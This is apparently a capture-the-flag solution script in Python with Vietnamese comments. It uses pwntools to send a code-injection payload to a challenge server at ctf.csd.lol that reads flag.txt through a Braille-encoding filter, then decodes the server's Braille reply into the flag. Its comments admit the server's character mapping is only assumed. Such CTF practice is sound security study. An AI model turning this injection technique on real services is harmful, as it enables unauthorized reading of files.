from pwn import *
import binascii

def solve():
    # Kết nối server
    try:
        r = remote('ctf.csd.lol', 5000)
    except:
        log.error("Không kết nối được.")
        return

    # Payload Python: open('flag.txt','rb').read().hex()
    # Chuyển sang định dạng Braille ASCII (CAPS LOCK)
    # Giả định server map: A -> a, B -> b, ...
    # Filename 'flag.txt' cũng sẽ được server decode thành 'flag.txt' (chữ thường)
    payload = "OPEN('FLAG.TXT','RB').READ().HEX()"
    
    log.info(f"Sending Payload: {payload}")
    
    # Gửi payload (đã encode thành bytes)
    r.sendline(payload.encode())

    # Nhận kết quả
    try:
        # Đọc đến khi đóng kết nối hoặc timeout
        response = r.recvall(timeout=3).decode(errors='ignore').strip()
        
        if not response:
            log.error("Server trả về rỗng (0B). Payload có thể vẫn sai cú pháp hoặc server crash.")
            return
            
        log.info(f"Received Braille Data: {response}")
        
        # --- Giải mã Braille Output ---
        # Server trả về Braille, ta cần dịch nó về Hex.
        # Mapping đơn giản cho các ký tự Hex (0-9, a-f)
        braille_map = {
            # Braille Unicode -> Hex Char
            '⠁': 'a', '⠃': 'b', '⠉': 'c', '⠙': 'd', '⠑': 'e', '⠋': 'f',
            '⠴': '0', '⠂': '1', '⠆': '2', '⠒': '3', '⠲': '4', 
            '⠢': '5', '⠖': '6', '⠶': '7', '⠦': '8', '⠔': '9',
            # Braille ASCII -> Hex Char (Trường hợp server trả về ASCII)
            'A': 'a', 'B': 'b', 'C': 'c', 'D': 'd', 'E': 'e', 'F': 'f',
            '0': '0', '1': '1', '2': '2', '3': '3', '4': '4', 
            '5': '5', '6': '6', '7': '7', '8': '8', '9': '9'
        }
        
        decoded_hex = ""
        for char in response:
            if char in braille_map:
                decoded_hex += braille_map[char]
            # Nếu là ký tự a-z thường hoặc 0-9 thường (ASCII), giữ nguyên
            elif char in '0123456789abcdef':
                decoded_hex += char
            # Nếu là ký tự in hoa A-F, chuyển về thường
            elif char in 'ABCDEF':
                decoded_hex += char.lower()
                
        log.info(f"Decoded Hex: {decoded_hex}")
        
        if decoded_hex:
            flag = binascii.unhexlify(decoded_hex).decode(errors='ignore')
            print("\n" + "="*40)
            print(f"FLAG: {flag}")
            print("="*40 + "\n")
        
    except Exception as e:
        log.error(f"Lỗi xử lý: {e}")

if __name__ == '__main__':
    solve()